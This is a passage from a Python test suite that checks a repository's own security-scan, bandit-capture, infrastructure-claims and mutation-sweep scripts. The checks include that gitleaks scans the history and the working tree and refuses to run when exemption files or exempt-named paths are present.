    removed fails."""
    text = (_ROOT / "SECURITY.md").read_text()
    base = _security_section_digests(text)
    assert _readme_sections_off_their_pins(base, _SECURITY_SECTION_SHA256) == [], (
        "SECURITY.md sections changed: read them and take the pins in _SECURITY_SECTION_SHA256 again")
    words = "Source, tests, generated results and infrastructure definitions. Nothing else."
    assert text.count(words) == 1
    moved = _security_section_digests(text.replace(words, words.replace("Nothing else.", "And images.")))
    assert [k for k in base if base[k] != moved.get(k)] == ["## What is in this repository"]
    digits = re.search(r"Bandit reports (\d+) findings", text)
    assert digits, "SECURITY.md no longer states bandit's total"
    assert _security_section_digests(text.replace(digits.group(0), "Bandit reports 1 findings")) == base
    other = re.search(r"AWS-\d{4}", text)
    assert other, "SECURITY.md no longer names a trivy check"
    assert _security_section_digests(text.replace(other.group(0), "AWS-9999")) != base, (
        "a figure the bandit capture does not rewrite is held by the pin")
    assert set(_security_section_digests(text + "\n## Another\n")) - set(base) == {"## Another"}


def test_the_git_test_s_skip_check_fails_on_a_mark_a_second_skip_or_another_guard():
    """The check behind SECURITY.md's "its own code skips it only where git
    is not installed" fails on a skip mark, a module-level mark, a second
    skip, an else beside the guard, a guard that asks anything else, and the
    test renamed."""
    source = (_ROOT / "tests" / "test_experiments.py").read_text()
    head = "def test_the_dirty_tree_argv_is_one_git_actually_accepts(tmp_path, monkeypatch):\n"
    guard = "    if mod.shutil.which(\"git\") is None:\n"
    skip = "        pytest.skip(\"git is not installed, so git cannot be asked\")\n"
    assert source.count(head) == source.count(guard + skip) == 1
    assert _the_git_test_is_skipped_only_without_git(source)
    for label, changed in (
            ("a skip mark", source.replace(head, "@pytest.mark.skipif(True, reason='x')\n" + head)),
            ("a module-level mark", source + "\npytestmark = pytest.mark.skip\n"),
            ("a second skip", source.replace(guard + skip, guard + skip + "    pytest.skip('x')\n")),
            ("an else", source.replace(guard + skip, guard + skip + "    else:\n        pass\n")),
            ("another guard", source.replace(guard, "    if True:\n")),
            ("renamed", source.replace(head, head.replace("accepts", "accepted")))):
        assert source != changed, label
        assert not _the_git_test_is_skipped_only_without_git(changed), label


def test_the_dirty_tree_argv_is_one_git_actually_accepts(tmp_path, monkeypatch):
    """The argv, SENT TO GIT, because that is what proves it is accepted.

    Asserting only that `-c` appears at a lower index than `status` would be
    satisfied by `["git", "-c", "-C", ROOT, "status", "--porcelain"]`, which
    git rejects outright with exit 128: a check on the SHAPE of a command
    line rather than on whether the command runs.

    `mod.subprocess` is used here instead of an import of subprocess: this
    suite's own published bandit figures count `import subprocess` per file,
    and a gate that moves the thing it measures is the wrong gate. It is
    run against a repository this test creates, so a checkout with no `.git`
    asks git just the same; it is skipped only where git is not installed.
    """
    mod = _sweep_module()
    if mod.shutil.which("git") is None:
        pytest.skip("git is not installed, so git cannot be asked")
    made = mod.subprocess.run(["git", "init", "-q", str(tmp_path)],
                              capture_output=True, text=True)
    assert made.returncode == 0, made.stderr

    class _Recorder:
        def __init__(self):
            self.argv = None

        def run(self, *a, **k):
            self.argv = a[0]

            class _R:
                returncode, stdout, stderr = 0, "", ""
            return _R()

    run = mod.subprocess.run
    rec = _Recorder()
    monkeypatch.setattr(mod, "subprocess", rec)
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    mod.tree_is_clean()
    argv = list(rec.argv)
    monkeypatch.undo()

    assert argv[0] == "git" and "status" in argv, argv
    assert str(tmp_path) in argv, argv
    proof = run(argv, capture_output=True, text=True)
    assert proof.returncode not in (128, 129), (
        "git REFUSES the command line this function builds (exit %d: %s). A "
        "refused invocation reads nothing, and the branch below turns that "
        "into 'clean'." % (proof.returncode, proof.stderr.strip()[:120]))


def test_the_sweep_refuses_a_target_that_is_not_unique_or_a_mutant_that_does_not_parse(
        tmp_path, monkeypatch, capsys):
    """A Python, YAML (.yaml or .yml) or JSON mutant that no longer parses, a
    Python, YAML or JSON file that does not parse as it stands, a file whose
    parser cannot run, a target found twice or not at all, a file that is
    missing, and a named test that does not collect are each refused before
    anything is scored; the same entries made sound are not."""
    mod = _sweep_module()
    (tmp_path / "m.yaml").write_text("a: [1, 2]\nb: 3\nb2: 3\n")
    (tmp_path / "m.py").write_text("x = (1, 2)\n")
    (tmp_path / "m.json").write_text('{"a": [1, 2]}\n')
    (tmp_path / "m.yml").write_text("a: [1, 2]\n")
    (tmp_path / "bad.yaml").write_text("a: [1, 2\n")
    (tmp_path / "bad.yml").write_text("a: [1, 2\n")
    (tmp_path / "bad.py").write_text("x = (1, 2\n")
    (tmp_path / "bad.json").write_text('{"a": [1, 2\n')

    class _Done:
        returncode, stdout = 0, ""

    class _NotCollected:
        returncode, stdout = 4, "ERROR: not found: t.py::t"
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "readme_label_problems", lambda: [])
    monkeypatch.setattr(mod.subprocess, "run", lambda *a, **k: _Done())
    for entry, why in (
            ({"name": "breaks the list", "file": "m.yaml", "find": "[1, 2]",
              "replace": "[1, 2", "test": "t.py::t"}, "the mutant does not parse"),
            ({"name": "breaks the tuple", "file": "m.py", "find": "(1, 2)",
              "replace": "(1, 2", "test": "t.py::t"}, "the mutant does not parse"),
            ({"name": "breaks the object", "file": "m.json", "find": "[1, 2]",
              "replace": "[1, 2", "test": "t.py::t"}, "the mutant does not parse"),
            ({"name": "breaks the .yml list", "file": "m.yml", "find": "[1, 2]",
              "replace": "[1, 2", "test": "t.py::t"}, "the mutant does not parse"),
            ({"name": "a broken file", "file": "bad.yaml", "find": "[1, 2",
              "replace": "[1, 3", "test": "t.py::t"}, "does not parse as it stands"),
            ({"name": "a broken .yml file", "file": "bad.yml", "find": "[1, 2",
              "replace": "[1, 3", "test": "t.py::t"}, "does not parse as it stands"),
            ({"name": "a broken Python file", "file": "bad.py", "find": "(1, 2",
              "replace": "(1, 3", "test": "t.py::t"}, "does not parse as it stands"),
            ({"name": "a broken JSON file", "file": "bad.json", "find": "[1, 2",
              "replace": "[1, 3", "test": "t.py::t"}, "does not parse as it stands"),
            ({"name": "names two places", "file": "m.yaml", "find": ": 3",
              "replace": ": 4", "test": "t.py::t"}, "found 2 times"),
            ({"name": "names no place", "file": "m.yaml", "find": ": 5",
              "replace": ": 4", "test": "t.py::t"}, "found 0 times"),
            ({"name": "names no file", "file": "gone.yaml", "find": ": 3",
              "replace": ": 4", "test": "t.py::t"}, "missing file: gone.yaml")):
        monkeypatch.setattr(mod, "MUTATIONS", [entry])
        with pytest.raises(SystemExit) as stop:
            mod.refuse_unless_ready()
        assert stop.value.code == 2, entry["name"]
        assert why in capsys.readouterr().out, entry["name"]
    sound = [{"name": "fine", "file": "m.yaml", "find": "[1, 2]", "replace": "[1, 3]", "test": "t.py::t"},
             {"name": "fine py", "file": "m.py", "find": "(1, 2)", "replace": "(1, 3)", "test": "t.py::t"},
             {"name": "fine json", "file": "m.json", "find": "[1, 2]", "replace": "[1, 3]",
              "test": "t.py::t"},
             {"name": "fine yml", "file": "m.yml", "find": "[1, 2]", "replace": "[1, 3]",
              "test": "t.py::t"}]
    monkeypatch.setattr(mod, "MUTATIONS", sound)
    mod.refuse_unless_ready()
    with monkeypatch.context() as patched:
        patched.setitem(sys.modules, "yaml", None)
        with pytest.raises(SystemExit) as stop:
            mod.refuse_unless_ready()
        assert stop.value.code == 2
        assert "does not parse as it stands" in capsys.readouterr().out
    monkeypatch.setattr(mod.subprocess, "run", lambda *a, **k: _NotCollected())
    with pytest.raises(SystemExit) as stop:
        mod.refuse_unless_ready()
    assert stop.value.code == 2
    assert "do not collect" in capsys.readouterr().out


def test_the_sweep_refuses_two_entries_that_share_a_name(tmp_path, monkeypatch, capsys):
    """Two entries of one name are refused before anything is scored, and
    the same two entries under their own names are not."""
    mod = _sweep_module()
    (tmp_path / "m.yaml").write_text("a: [1, 2]\nb: 3\n")

    class _Done:
        returncode, stdout = 0, ""
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "readme_label_problems", lambda: [])
    monkeypatch.setattr(mod.subprocess, "run", lambda *a, **k: _Done())
    first = {"name": "one name", "file": "m.yaml", "find": "[1, 2]",
             "replace": "[1, 3]", "test": "t.py::t"}
    second = {"name": "one name", "file": "m.yaml", "find": "b: 3",
              "replace": "b: 4", "test": "t.py::u"}
    monkeypatch.setattr(mod, "MUTATIONS", [first, second])
    with pytest.raises(SystemExit) as stop:
        mod.refuse_unless_ready()
    assert stop.value.code == 2
    assert "two entries share the name: one name" in capsys.readouterr().out
    monkeypatch.setattr(mod, "MUTATIONS", [first, dict(second, name="another name")])
    mod.refuse_unless_ready()


def test_the_sweep_clears_the_sentinel_only_after_the_file_is_back():
    """The order, observed and not inferred.

    The fakes record the order in which the file comes back and the sentinel
    is cleared, so swapping the two lines turns it red. The order is the
    whole reason the sentinel is evidence: clear it first and there is an
    instant in which a mutant is on disk with nothing naming it.
    """
    mod = _sweep_module()
    order = []

    class _Target:
        def write_text(self, text):
            order.append("restore")

    class _Sentinel:
        def unlink(self, missing_ok=False):
            order.append("clear sentinel")

    real = mod.SENTINEL
    try:
        mod.SENTINEL = _Sentinel()
        mod.restore_target(_Target(), "ORIGINAL\n")
    finally:
        mod.SENTINEL = real
    assert order == ["restore", "clear sentinel"], (
        "the sentinel was cleared before the file came back: %r" % (order,))


def test_the_heredoc_guard_refuses_a_bool_at_the_start_of_the_text():
    """`type(end) is int` AND NOT `isinstance`, probed where it can matter.

    The guard's docstring gives a reason, bool subclasses int, so
    `isinstance(True, int)` is True, and a probe at i == 4 cannot show it,
    where `True > 4` is False and `isinstance` would refuse `True` anyway. AT
    i == 0, `True > 0` IS TRUE, so the two spellings differ and the
    docstring's reason is the only thing keeping the loop bounded.
    """
    mod = _infra_module()
    real = mod._skip_heredoc
    try:
        mod._skip_heredoc = lambda t, i: True
        assert mod._heredoc_jump("<<EOT\nbody\nEOT\n", 0) is None, (
            "`True` was accepted as an index to continue from 0, which is the "
            "case `isinstance` cannot refuse and `type(...) is int` can")
    finally:
        mod._skip_heredoc = real


def test_the_bandit_capture_refuses_a_moving_tag_and_a_failed_run():
    """The two most likely inputs, and a 'digest' that is a tag.

    `BANDIT="bandit:latest"` parses perfectly and would be published as the
    reading's image while SECURITY.md calls it a pinned digest. The missing
    and truncated JSON cases are what a failed `docker run >` leaves behind,
    so they are the two most likely inputs this script ever sees and each one
    has to produce a message rather than a traceback.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "capture_bandit_paths", root / "scripts" / "capture_bandit.py")
    cap = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(cap)

    assert cap.image_digest('BANDIT="bandit:latest"') is None
    assert cap.image_digest('BANDIT="$SOME_TAG"') is None
    assert cap.image_digest('BANDIT="x@sha256:' + "a" * 64 + '"') is not None
    # The real script still parses, or the refusals above prove nothing.
    assert cap.image_digest((root / "scripts" / "security_scan.sh").read_text()), (
        "security_scan.sh's BANDIT= line no longer names an @sha256: digest")


def test_the_bandit_capture_refuses_a_missing_or_truncated_run(
        tmp_path, monkeypatch, capsys):
    """`main()` refuses a missing report, a truncated one and one of the
    wrong shape with a message and exit code 2, not a traceback, and writes
    no reading in any of them: a refusal that still writes the reading has
    not refused.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "capture_bandit_main", root / "scripts" / "capture_bandit.py")
    cap = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(cap)
    # The reading is redirected so a refusal test cannot touch the shipped
    # file even if the refusal it is testing has been removed.
    out = tmp_path / "reading.json"
    monkeypatch.setattr(cap, "READING", out)

    missing = tmp_path / "never-written.json"
    monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(missing)])
    assert cap.main() == 2
    said = capsys.readouterr().out
    assert str(missing) in said and "docker run" in said
    assert "Traceback" not in said

    truncated = tmp_path / "half.json"
    truncated.write_text('{"results": [{"test_id": "B10')
    monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(truncated)])
    assert cap.main() == 2
    said = capsys.readouterr().out
    assert "not valid JSON" in said and "Traceback" not in said

    for body in ("[]", "null"):
        shaped = tmp_path / "shape.json"
        shaped.write_text(body)
        monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(shaped)])
        assert cap.main() == 2, body
        assert "another shape" in capsys.readouterr().out

    # A report whose results are not a list, and a path that is a folder.
    for body in ('{"results": null, "generated_at": "2020-01-02T03:04:05Z", '
                 '"metrics": {"_totals": {"loc": 10}}}',
                 '{"results": "x", "generated_at": "2020-01-02T03:04:05Z", '
                 '"metrics": {"_totals": {"loc": 10}}}'):
        shaped = tmp_path / "listless.json"
        shaped.write_text(body)
        monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(shaped)])
        assert cap.main() == 2, body
        assert "Traceback" not in capsys.readouterr().out
        assert not out.exists(), body
    folder = tmp_path / "a-folder"
    folder.mkdir()
    monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(folder)])
    assert cap.main() == 2
    assert str(folder) in capsys.readouterr().out

    # A run that could not read its files, or read no lines, is refused.
    for body in ('{"errors": [{"filename": "/src/a.py"}], "results": [], '
                 '"generated_at": "2020-01-02T03:04:05Z", '
                 '"metrics": {"_totals": {"loc": 10}}}',
                 '{"errors": [], "results": [], '
                 '"generated_at": "2020-01-02T03:04:05Z", '
                 '"metrics": {"_totals": {"loc": 0}}}'):
        shaped = tmp_path / "unread.json"
        shaped.write_text(body)
        monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(shaped)])
        assert cap.main() == 2, body
        assert "errors or no lines scanned" in capsys.readouterr().out

    # A document with no `results` list, and one with no `generated_at`, are
    # not bandit runs and are refused.
    for body, said in (('{"errors": [], "generated_at": "2020-01-02T03:04:05Z", '
                        '"metrics": {"_totals": {"loc": 10}}}', "no `results` list"),
                       ('{"errors": [], "results": [], '
                        '"metrics": {"_totals": {"loc": 10}}}', "no `generated_at`")):
        shaped = tmp_path / "partial.json"
        shaped.write_text(body)
        monkeypatch.setattr(cap.sys, "argv", ["capture_bandit.py", str(shaped)])
        assert cap.main() == 2, body
        assert said in capsys.readouterr().out, body

    assert not out.exists(), "a refused capture wrote a reading anyway"


# --- the HCL scanners' bound, and the sweep's git and recovery checks ----

def _infra_module():
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "check_infra_jump", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "check_infra_claims.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _sweep_module():
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "mutation_suite_repair", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "mutation_suite.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


#: The path patterns gitleaks v8.30.1's default config exempts: its global
#: allowlist, then the paths its rules exempt for themselves.
GITLEAKS_EXEMPT_PATHS = [
    r'gitleaks\.toml',
    r'(?i)\.(?:bmp|gif|jpe?g|png|svg|tiff?)$',
    r'(?i)\.(?:eot|[ot]tf|woff2?)$',
    r'(?i)\.(?:docx?|xlsx?|pdf|bin|socket|vsidx|v2|suo|wsuo|.dll|pdb|exe|gltf)$',
    r'go\.(?:mod|sum|work(?:\.sum)?)$',
    r'(?:^|/)vendor/modules\.txt$',
    r'(?:^|/)vendor/(?:github\.com|golang\.org/x|google\.golang\.org|gopkg\.in|istio\.io|k8s\.io|sigs\.k8s\.io)(?:/.*)?$',
    r'(?:^|/)gradlew(?:\.bat)?$',
    r'(?:^|/)gradle\.lockfile$',
    r'(?:^|/)mvnw(?:\.cmd)?$',
    r'(?:^|/)\.mvn/wrapper/MavenWrapperDownloader\.java$',
    r'(?:^|/)node_modules(?:/.*)?$',
    r'(?:^|/)(?:deno\.lock|npm-shrinkwrap\.json|package-lock\.json|pnpm-lock\.yaml|yarn\.lock)$',
    r'(?:^|/)bower_components(?:/.*)?$',
    r'(?:^|/)(?:angular|bootstrap|jquery(?:-?ui)?|plotly|swagger-?ui)[a-zA-Z0-9.-]*(?:\.min)?\.js(?:\.map)?$',
    r'(?:^|/)javascript\.json$',
    r'(?:^|/)(?:Pipfile|poetry)\.lock$',
    r'(?i)(?:^|/)(?:v?env|virtualenv)/lib(?:64)?(?:/.*)?$',
    r'(?i)(?:^|/)(?:lib(?:64)?/python[23](?:\.\d{1,2})+|python/[23](?:\.\d{1,2})+/lib(?:64)?)(?:/.*)?$',
    r'(?i)(?:^|/)[a-z0-9_.]+-[0-9.]+\.dist-info(?:/.+)?$',
    r'(?:^|/)vendor/(?:bundle|ruby)(?:/.*?)?$',
    r'\.gem$',
    r'verification-metadata\.xml',
    r'Database.refactorlog',
    r'(?:^|/)\.git$',
    r'(?:^|/)@octokit/auth-token/README\.md$',
    r'\.bb$',
    r'\.bbappend$',
    r'\.bbclass$',
    r'\.inc$',
]


def test_the_security_scan_reads_the_tree_and_lets_nothing_exempt_a_finding(
        tmp_path):
    """Gitleaks runs once over the history and once over the working tree of
    the whole checkout, each ignoring inline allow comments and taking no
    config, ignore path or log filter, and the scan refuses to start beside a
    file that would exempt a finding (a symbolic link by that name too) or
    while any path in the tree or the history has a name gitleaks' default
    config exempts.

    The script runs through the mutation module's `subprocess` handle, by an
    absolute path, and stops before any scanner starts."""
    root = pathlib.Path(__file__).resolve().parent.parent
    scan = (root / "scripts" / "security_scan.sh").read_text()
    body = "\n".join(l for l in scan.split("\n")
                     if not l.lstrip(" \t").startswith("#"))
    calls = re.findall(r'(docker run [^\n]*"\$GITLEAKS") \\\n\s*(detect[^\n]*)',
                       body)
    runs = [d for _, d in calls]
    assert len(runs) == 2, runs
    assert ["--no-git" in r for r in runs] == [False, True], runs
    assert all("--ignore-gitleaks-allow" in r for r in runs), runs
    assert all(r.split() == ["detect"] + (["--no-git"] if i else [])
               + ["--source=/src", "--no-banner", "--redact",
                  "--ignore-gitleaks-allow"]
               for i, r in enumerate(runs)), runs
    assert [c for c, _ in calls] == [
        'docker run --rm -v "$HERE:/src:ro" "$GITLEAKS"',
        'docker run --rm -v "$HERE:/src:ro" "${MASKS[@]}" "$GITLEAKS"'], calls
    assert "for d in .venv .git terraform/.terraform; do" in body
    listed = re.search(r"EXEMPT_PATHS=\(\n(.*?)\n\)", body, re.S)
    assert listed is not None
    assert [l.strip(" \t").strip("'") for l in listed.group(1).split("\n")] == \
        GITLEAKS_EXEMPT_PATHS
    mod = _sweep_module()
    # A PATH holding only what the script needs before its first scanner,
    # and a docker that fails loudly, so a refusal that does not fire cannot
    # start a real container.
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for tool in ("dirname", "find", "sed", "grep", "git", "mktemp", "tr", "rm"):
        (bin_dir / tool).symlink_to("/usr/bin/" + tool)
    (bin_dir / "docker").write_text("#!/bin/sh\necho docker reached >&2\nexit 99\n")
    (bin_dir / "docker").chmod(0o755)
    for name in (".gitleaksignore", ".gitleaks.toml"):
        for link in (False, True):
            case = tmp_path / ("%s-%s" % (name, link))
            (case / "scripts").mkdir(parents=True)
            (case / "scripts" / "security_scan.sh").write_text(scan)
            if link:
                (case / name).symlink_to(case / "absent")
            else:
                (case / name).write_text("")
            proc = mod.subprocess.run(
                ["/bin/bash", str(case / "scripts" / "security_scan.sh")],
                capture_output=True, text=True, timeout=60,
                env={"PATH": str(bin_dir)})
            assert proc.returncode == 1, (name, link, proc.stderr)
            assert "REFUSING TO SCAN: %s" % name in proc.stderr, proc.stderr
    # A file gitleaks' default config skips by its name, in the tree, and one
    # that exists only in the history.
    for i, rel in enumerate(("scripts/gitleaks.toml", "tests/node_modules/x.js",
                             "docs/x.PNG", "poetry.lock", "venv/lib/a.py")):
        case = tmp_path / ("named-%d" % i)
        (case / "scripts").mkdir(parents=True)
        (case / "scripts" / "security_scan.sh").write_text(scan)
        (case / rel).parent.mkdir(parents=True, exist_ok=True)
        (case / rel).write_text("x\n")
        proc = mod.subprocess.run(
            ["/bin/bash", str(case / "scripts" / "security_scan.sh")],
            capture_output=True, text=True, timeout=60,
            env={"PATH": str(bin_dir)})
        assert proc.returncode == 1, (rel, proc.stderr)
        assert "exempts these by name" in proc.stderr, proc.stderr
        assert "/src/" + rel in proc.stderr, proc.stderr
    # A grep that cannot run is a check that did not happen, and refuses.
    no_grep = tmp_path / "bin-no-grep"
    no_grep.mkdir()
    for tool in ("dirname", "find", "sed", "mktemp", "tr", "rm"):
        (no_grep / tool).symlink_to("/usr/bin/" + tool)
    (no_grep / "docker").symlink_to(bin_dir / "docker")
    clean_case = tmp_path / "no-grep"
    (clean_case / "scripts").mkdir(parents=True)
    (clean_case / "scripts" / "security_scan.sh").write_text(scan)
    proc = mod.subprocess.run(
        ["/bin/bash", str(clean_case / "scripts" / "security_scan.sh")],
        capture_output=True, text=True, timeout=60, env={"PATH": str(no_grep)})
    assert proc.returncode == 1, proc.stderr
    assert "exempt-name check could not run" in proc.stderr, proc.stderr
    history = tmp_path / "history"
    (history / "scripts").mkdir(parents=True)
    (history / "scripts" / "security_scan.sh").write_text(scan)
    git = ["git", "-C", str(history), "-c", "user.name=t", "-c",
           "user.email=t@t", "-c", "commit.gpgsign=false"]
    (history / "yarn.lock").write_text("x\n")
    for argv in (["init", "-q"], ["add", "-A"], ["commit", "-qm", "a"],
                 ["rm", "-q", "yarn.lock"], ["commit", "-qm", "b"]):
        mod.subprocess.run(git + argv, check=True, capture_output=True,
                           env={"PATH": str(bin_dir), "HOME": str(tmp_path)})
    assert not (history / "yarn.lock").exists()
    proc = mod.subprocess.run(
        ["/bin/bash", str(history / "scripts" / "security_scan.sh")],
        capture_output=True, text=True, timeout=60,
        env={"PATH": str(bin_dir), "HOME": str(tmp_path)})
    assert proc.returncode == 1 and "/src/yarn.lock" in proc.stderr, proc.stderr
    # A name git quotes in its listings (non-ASCII), in the history only.
    quoted = tmp_path / "quoted"
    (quoted / "scripts").mkdir(parents=True)
    (quoted / "scripts" / "security_scan.sh").write_text(scan)
    git_q = ["git", "-C", str(quoted)] + git[3:]
    (quoted / "caf\u00e9.png").write_text("x\n")
    for argv in (["init", "-q"], ["add", "-A"], ["commit", "-qm", "a"],
                 ["rm", "-q", "caf\u00e9.png"], ["commit", "-qm", "b"]):
        mod.subprocess.run(git_q + argv, check=True, capture_output=True,
                           env={"PATH": str(bin_dir), "HOME": str(tmp_path)})
    proc = mod.subprocess.run(
        ["/bin/bash", str(quoted / "scripts" / "security_scan.sh")],
        capture_output=True, text=True, timeout=60,
        env={"PATH": str(bin_dir), "HOME": str(tmp_path)})
    assert proc.returncode == 1 and "/src/caf\u00e9.png" in proc.stderr, proc.stderr
    # A history the listing cannot read stops the scan before any scanner.
    (quoted / ".git" / "HEAD").write_text("garbage\n")
    proc = mod.subprocess.run(
        ["/bin/bash", str(quoted / "scripts" / "security_scan.sh")],
        capture_output=True, text=True, timeout=60,
        env={"PATH": str(bin_dir), "HOME": str(tmp_path)})
    assert proc.returncode not in (0, 1) and "docker reached" not in proc.stderr, (
        proc.returncode, proc.stderr)
    clean = tmp_path / "clean"
    (clean / "scripts").mkdir(parents=True)
    (clean / "scripts" / "security_scan.sh").write_text(scan)
    proc = mod.subprocess.run(
        ["/bin/bash", str(clean / "scripts" / "security_scan.sh")],
        capture_output=True, text=True, timeout=60, env={"PATH": str(bin_dir)})
    assert "docker reached" in proc.stderr and "REFUSING" not in proc.stderr


def _sweep_entry(mod, tmp_path, monkeypatch, outcome):
    """One fake entry over a file in tmp_path; its test run returns
    `outcome` (returncode, stdout) or raises TimeoutExpired for None."""
    import types
    timeout_expired = mod.subprocess.TimeoutExpired
    (tmp_path / "t.py").write_text("x = 1\n")
    (tmp_path / ".results_rebuild-1").mkdir(exist_ok=True)
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", tmp_path / ".mutation-sweep-mutating")
    purged = []
    monkeypatch.setattr(mod, "purge_bytecode", lambda: purged.append(1))

    def run(cmd, **kw):
        assert (tmp_path / "t.py").read_text() == "x = 2\n"
        (tmp_path / ".results_rebuild-9").mkdir()
        (tmp_path / ".results_rebuild-9" / "a.json").write_text("{}")
        if outcome is None:
            raise timeout_expired(cmd, 1)
        return types.SimpleNamespace(returncode=outcome[0], stdout=outcome[1])
    monkeypatch.setattr(mod, "subprocess", types.SimpleNamespace(
        run=run, TimeoutExpired=timeout_expired))
    entry = {"name": "n", "file": "t.py", "find": "x = 1\n",
             "replace": "x = 2\n", "test": "tests/t.py::t"}
    return entry, purged


def test_the_sweep_scores_only_a_failed_test_as_caught(tmp_path, monkeypatch,
                                                       capsys):
    """A failed test is caught; an error, a usage error, a pass, an empty
    collection and a timeout are not. Each run puts the file back, purges
    bytecode and removes the scratch tree the entry made, and only that one."""
    for outcome, want in (((1, "1 failed in 0.1s"), True),
                          ((1, "1 error in 0.1s"), False),
                          ((2, "Interrupted: 1 error"), False),
                          ((2, "1 failed, 1 error in 0.1s\nInterrupted"), False),
                          ((0, "1 passed in 0.1s"), False),
                          ((5, "no tests ran in 0.1s"), False),
                          (None, False)):
        mod = _sweep_module()
        entry, purged = _sweep_entry(mod, tmp_path, monkeypatch, outcome)
        assert mod.run_one(entry) is want, outcome
        assert (tmp_path / "t.py").read_text() == "x = 1\n"
        assert not (tmp_path / ".mutation-sweep-mutating").exists()
        assert purged, outcome
        assert not (tmp_path / ".results_rebuild-9").exists(), outcome
        assert (tmp_path / ".results_rebuild-1").is_dir()


def test_the_sweep_refuses_to_start_unless_ready_and_fails_on_a_miss(
        monkeypatch, capsys):
    """A failed repair, a dirty tree, a red suite and a test that fails
    alone each stop the sweep with exit 2 before any entry runs; a miss
    exits 1; all caught exits 0."""
    def sweep(repaired=True, clean=True, green=True, alone=(), caught=True):
        mod = _sweep_module()
        ran = []
        monkeypatch.setattr(mod, "MUTATIONS", [{"name": "n"}])
        monkeypatch.setattr(mod, "repair_interrupted_sweep",
                            lambda: (repaired, ""))
        monkeypatch.setattr(mod, "tree_is_clean", lambda: (clean, ""))
        monkeypatch.setattr(mod, "purge_bytecode", lambda: None)
        monkeypatch.setattr(mod, "refuse_unless_ready", lambda: None)
        monkeypatch.setattr(mod, "suite_is_green", lambda: (green, ""))
        monkeypatch.setattr(mod, "named_tests_pass_alone", lambda: list(alone))
        monkeypatch.setattr(mod, "run_one", lambda m: ran.append(m) or caught)
        try:
            mod.main()
            code = 0
        except SystemExit as exc:
            code = exc.code
        return code, ran, capsys.readouterr().out
    for kwargs in ({"repaired": False}, {"clean": False}, {"green": False},
                   {"alone": ["tests/x.py::t"]}):
        code, ran, out = sweep(**kwargs)
        assert code == 2 and not ran and "REFUSING TO START" in out, kwargs
    code, ran, out = sweep(caught=False)
    assert code == 1 and "0 of 1 caught" in out and "NOT CAUGHT" in out
    code, ran, out = sweep()
    assert code == 0 and ran and "1 of 1 caught" in out


def _run_one_claim(mod, name, rel, edit, capsys):
    """main() over one invariant with `rel` edited; (exit code, output)."""
    claim = next(i for i in mod.INVARIANTS if i[0] == name)
    original = mod._text(rel)
    mod.INVARIANTS[:] = [claim]
    mod._OVERRIDES[rel] = edit(original)
    capsys.readouterr()
    try:
        mod.main()
        code = 0
    except SystemExit as exc:
        code = exc.code
    finally:
        mod._OVERRIDES.clear()
    return code, capsys.readouterr().out


def test_the_claims_check_fails_a_claim_that_is_neither_stated_nor_held(capsys):
    """A claim whose promise and enforcement have both gone fails the run,
    a promise that stands only inside an HTML comment, closed or not, is not
    stated, and a promise re-cased is still a promise."""
    mod = _infra_module()
    rel = "terraform/modules/cluster/main.tf"
    promise = ("# THE NODES ANSWER INSTANCE METADATA ONLY WITH A SESSION TOKEN, "
               "AND ONLY ONE\n# HOP AWAY.")
    no_template = ('\nresource "aws_eks_node_group" "extra2" {\n'
                   "  cluster_name  = aws_eks_cluster.this.name\n"
                   "  node_role_arn = aws_iam_role.node.arn\n"
                   "  subnet_ids    = var.subnet_ids\n}\n")
    assert mod._text(rel).count(promise) == 1

    code, out = _run_one_claim(
        mod, "the nodes require IMDSv2 one hop away", rel,
        lambda t: t.replace(promise, "# The nodes.") + no_template, capsys)
    assert code == 1, out
    assert "no longer promises this and the tree no longer does it" in out
    assert "each one is stated in the prose" not in out

    # A promise that stands only inside an HTML comment is not stated.
    mod = _infra_module()
    code, out = _run_one_claim(
        mod, "no argument in the stack branches or compares but the listed ones", "SECURITY.md",
        lambda t: "<!--\n" + t + "\n-->\n", capsys)
    assert code == 1 and "no longer promises it" in out, out
    mod = _infra_module()
    code, out = _run_one_claim(
        mod, "no argument in the stack branches or compares but the listed ones", "SECURITY.md",
        lambda t: "<!--\n" + t, capsys)
    assert code == 1 and "no longer promises it" in out, out

    mod = _infra_module()
    code, out = _run_one_claim(
        mod, "the nodes require IMDSv2 one hop away", rel,
        lambda t: t.replace(promise, promise.lower()) + no_template, capsys)
    assert code == 1, out
    assert "still promises this and the tree no longer does it" in out


def test_a_falsifier_that_only_crashes_its_predicate_proves_nothing():
    """A predicate that raises KeyError or a missed str.index on a broken tree
    has not decided anything, so the harness reports that falsifier; a
    reader's own ValueError refusal still counts as failing."""
    mod = _infra_module()
    rel = "terraform/main.tf"
    before = mod._text(rel).splitlines()[0]

    def lookup(_):
        def holds():
            if mod._text(rel).startswith("#X"):
                raise _
            return True
        return holds

    for exc, reported in ((KeyError("k"), True),
                          (ValueError("substring not found"), True),
                          (ValueError("a value this reader does not decode"), False)):
        mod.INVARIANTS[:] = [("probe", rel, "", lookup(exc),
                              [(rel, before, "#X" + before)])]
        found = mod.falsify()
        assert bool(found) is reported, (exc, found)
        if reported:
            assert "only by raising" in found[0], found


def test_a_hardened_container_is_accepted_whichever_key_it_lists_first():
